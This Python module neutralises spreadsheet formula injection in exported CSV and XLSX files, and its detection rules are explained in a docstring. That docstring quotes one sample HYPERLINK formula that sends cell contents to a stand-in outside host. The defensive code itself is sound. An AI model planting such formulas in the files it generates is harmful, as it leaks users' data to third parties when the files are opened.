"""Keep spreadsheet programs from running cell text as a formula.

CSV and XLSX files produced here (cleaned datasets, corrected datasets, diffs,
synthetic data) are opened in Excel, LibreOffice or Google Sheets. Those treat
a cell that starts with ``=``, ``+``, ``-`` or ``@`` as a formula, so a value
taken from an uploaded file or returned by the model, such as
``=HYPERLINK("https://example.com/?"&A1, "abrir")``, became a live formula in
the hands of whoever opened the download.

``neutralize_formulas`` prefixes such cells with a single quote, which the
programs show as plain text. The same files also go back into data pipelines,
where that quote is a change to the value, so only cells that can do harm are
touched:

* anything that starts with ``=``;
* a cell that starts with ``+``, ``-``, ``@``, a tab or a carriage return and
  contains ``(`` (a function call), ``|`` or ``!`` (DDE and references to
  other sheets or files) or ``=``.

Without a function call or a DDE link a formula can neither run a command nor
send data anywhere, so ordinary values keep their exact text: signed numbers
and phone numbers ("-5", "+55 (11) 99999-0000"), handles ("@usuario"), codes
and placeholders ("-pendente", "- item", "-10 kg").
"""

from __future__ import annotations

import re

import pandas as pd

_ALWAYS_FORMULA = "="
_FORMULA_START = ("+", "-", "@", "\t", "\r")
# What turns a cell starting with one of _FORMULA_START into a formula that
# calls a function, opens a DDE link or reads another sheet or file.
_FORMULA_PARTS = re.compile(r"[(|!=]")
# A sign followed only by digits, spaces and number punctuation.
_SIGNED_NUMBER = re.compile(r"[+-][\d\s().,/-]*")


def _neutralize(value):
    if not isinstance(value, str) or not value:
        return value
    if value.startswith(_ALWAYS_FORMULA):
        return "'" + value
    if (
        value.startswith(_FORMULA_START)
        and not _SIGNED_NUMBER.fullmatch(value)
        and _FORMULA_PARTS.search(value, 1)
    ):
        return "'" + value
    return value


def neutralize_formulas(df: pd.DataFrame) -> pd.DataFrame:
    """Return *df* with formula-like text cells made inert.

    Only text columns are touched; the frame passed in is not changed, so the
    same data can still be written as Parquet or JSON unaltered.
    """
    text_columns = [
        column
        for column in df.columns
        if df[column].dtype == object or pd.api.types.is_string_dtype(df[column])
    ]
    if not text_columns:
        return df
    safe = df.copy(deep=False)
    for column in text_columns:
        safe[column] = df[column].map(_neutralize)
    # Header cells are written too.
    renamed = {column: _neutralize(column) for column in safe.columns if isinstance(column, str)}
    return safe.rename(columns=renamed)
